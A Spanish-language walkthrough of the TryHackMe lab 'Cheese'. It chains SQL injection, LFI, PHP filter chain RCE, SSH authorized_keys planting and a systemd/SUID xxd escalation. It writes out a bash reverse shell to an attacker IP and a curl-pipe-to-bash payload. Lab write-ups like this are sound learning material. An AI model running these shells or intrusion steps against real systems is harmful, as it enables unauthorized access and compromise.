# Cheese — TryHackMe

## Información de la máquina

| Campo | Detalle |
|---|---|
| Plataforma | TryHackMe |
| Sistema | Linux |
| Dificultad | 🟢 Easy |

## Técnicas utilizadas

- SQL Injection
- Local File Inclusion (LFI)
- PHP Filter Chains y RCE
- Permisos de SSH authorized_keys
- systemd y SUID

## Enumeración

### Escaneo de puertos (Nmap)

Para empezar nuestro reconocimiento, lo hacemos con un escaneo de puertos con nmap para descubrir puertos abiertos, ver las versiones que corren en ellos y hacer un pequeño análisis de vulnerabilidades.

Nuestra sorpresa nada mas empezar el escaneo es la cantidad de puertos abiertos que existen, hay tantos puertos que es imposible analizar todos. 

![nmap1.png](images/nmap1.png)

Para poder ver puertos que nos interesan lo haremos con un escaneo de nmap con los puertos mas comunes con `--top-ports 10`

![nmaptopports.png](images/nmaptopports.png)

Podemos ver como el puerto 80 y el 22 estan abiertos por lo que ya sabemos que hay un servicio SSH y HTTP.

### Reconocimiento web

Como tenemos abierto el puerto HTTP vamos al navegador para ver si existe alguna web.

La web parece ser una tienda de quesos.

![web1.png](images/web1.png)

Nada interesante por aquí mas que un panel de login.

![loginpanel.png](images/loginpanel.png)

Probamos algunos nombres clásicos para loguearnos pero no nos sirve.

![loginfailed.png](images/loginfailed.png)

Para hacer algunas pruebas abrimos Burpsuite y capturamos la petición.

![burp1.png](images/burp1.png)

Intentamos alguna inyecciones SQL pero no conseguimos nada. Con la peticion capturada la guardamos e intentamos con SQLMap.

## Explotación

### SQLMap

 `sqlmap -r peticion.txt --dbs`   

Gracias al parametro `--tamper=space2comment` que pretende evadir filtros de seguridad, conseguimos una base de datos llamada users.

![sqlmap1.png](images/sqlmap1.png)

Probamos tablas y nos saca una tabla llamada users tambien.

![sqlmap2.png](images/sqlmap2.png)

Para el siguiente paso que son las columnas ya todo se va volviendo mas lento, pero conseguimos algunas columnas interesantes.

![sqlmap3.png](images/sqlmap3.png)

Intentamos dumpear las columnas user y password y conseguimos un usuario y un hash.

![sqlmap4.png](images/sqlmap4.png)

No somos capaces de descifrar el hash por lo que ahora disponemos de un usuario pero no de ninguna contraseña válida.

Analizamos bién el reporte de SQLMap y encontramos una pista, se trata de una URL muy interesante.

![pista.png](images/pista.png)

Esta nos lleva a lo que parece el panel de control del administrador.

![adminpanel.png](images/adminpanel.png)

Lo interesante es la URL que parece que `secret-script.php` esta cargando archivos  gracias a `?file=`  intentamos hacer la prueba leyendo `/etc/passwd`. Lo conseguimos y ahí está nuestro usuario comte.

![ultimetc.png](images/ultimetc.png)

Probamos los diferentes menús y en messages parece que nos indica que vamos en buen camino.

![mesages.png](images/mesages.png)

![mesagesi.png](images/mesagesi.png)

Fijándonos bien en la URL vemos que se esta utilizando filtros PHP, lo que podríamos usar para ejecutar código (RCE) y leerlo (LFI) con PHP Filter Chains que se aprovechan de los filtros para manipular flujos de datos en PHP.

### PHP Filter Chains

Después de informarnos un poco sobre el tema nos encontramos en github un generador PHP Filter Chain escrito en Python, nos lo descargamos.

[https://github.com/synacktiv/php_filter_chain_generator/blob/main/README.md](https://github.com/synacktiv/php_filter_chain_generator/blob/main/README.md)

verificamos si funciona.

Nos genera una cadena inmensa.

![chain.png](images/chain.png)

Esta cadena es un payload generado por el programa que utiliza una serie de filtros de PHP para codificar y luego decodificar un código PHP.

En este caso, el código <?php phpinfo(); ?> se transforma a través de múltiples conversiones de codificación (iconv, base64) antes de ser ejecutado en el servidor.

Pero como podríamos usarlo crear una reverse shell? encontramos una web que nos lo muestra.

[https://exploit-notes.hdks.org/exploit/web/security-risk/php-filters-chain/](https://exploit-notes.hdks.org/exploit/web/security-risk/php-filters-chain/)

#### Acceso inicial

Primero creamos un script de shell llamado **"revshell"** en la máquina local.

```bash
bash -i >& /dev/tcp/10.11.118.220/4444 0>&1
```

Después creamos una cadena con el generador con este chain 

 `'<?= curl -s -L 10.11.118.220/revshell|bash ?>'`

![chain2.png](images/chain2.png)

Ahora necesitaremos  iniciar un servidor web que aloje el script de shell y también iniciar un servidor en escucha al puerto 4444 como pusimos en nuestra revshell.

![server.png](images/server.png)

![ncescucha.png](images/ncescucha.png)

Interceptamos la petición con burpsuite y le colocamos la cadena que hemos generado.

![burpcadena.png](images/burpcadena.png)

Enviamos, y consegimos acceso como www-data.

![llegando.png](images/llegando.png)

Con acceso a la maquina hacemos tratamiento de tty y vamos al directorio `/home` para conseguir la flag pero se encuentra en el directorio del usuario comte y no tenemos permisos para leerla, por eso, debemos escalar privilegios.

## Escalada de privilegios

### De www-data a comte

Mirando los directorios vemos que existe un directorio .ssh, accedemos a el y comprobamos que existe un archivo authorized_keys pero se encuentra vacío.

![directorios.png](images/directorios.png)

Volvemos a nuestra máquina y generamos una llave con ssh-keygen.

Vamos al directorio donde esta la llave y la copiamos.

![generarclave.png](images/generarclave.png)

Una vez copiado la añadimos al archivo authorized_keys.

![echoclave.png](images/echoclave.png)

Ahora ya tenemos nuestra llave lista para usar para conectarnos por ssh como comte.

![ssh1.png](images/ssh1.png)

### Acceso a archivos de root

Empezamos nuestra escalada a root por el comando `sudo -l` para ver nuestros privilegios sudoers.

![sudol.png](images/sudol.png)

Nos dice que podemos  recargar, iniciar, reiniciar y habilitar el servicio exploit.timer sin contraseña con systemctl con privilegios sudo.

Veamos que es lo que hace este servicio.

![exploitimer1.png](images/exploitimer1.png)

El archivo exploit.timer esta incompleto, le falta el OnBootSec para que ejecute despes de iniciar el servicio,como podemos modificarlo le pondremos 4 segundos. este, esta relacionado con exploit.service asi que veamos de que se trata.

![expservice.png](images/expservice.png)

Este codigo  está configurado para copiar /usr/bin/xxd a /opt/xxd y asignarle el bit SUID (+s), lo que nos dara permisos suid.

Habilitamos el servicio y lo iniciamos.

Ya tenemos copiado el binario xxd al archivo `/opt`

![casiroot.png](images/casiroot.png)

buscamos nuestros binarios suid para asegurar que este alli.

![suid.png](images/suid.png)

Ahora buscaremos en GTFO bins para que nos indique como utilizarlo.

![Captura desde 2025-02-12 20-31-16.png](images/Captura_desde_2025-02-12_20-31-16.png)

El comando no nos permite directamente convertirnos en root pero si leer archivos como root, de este modo podemos sin problema leer la flag de su directorio.

![root.png](images/root.png)

## Máquina comprometida

Se consiguió acceso al usuario comte y se verificó la lectura de la flag de root. No se obtuvo una shell interactiva como root.
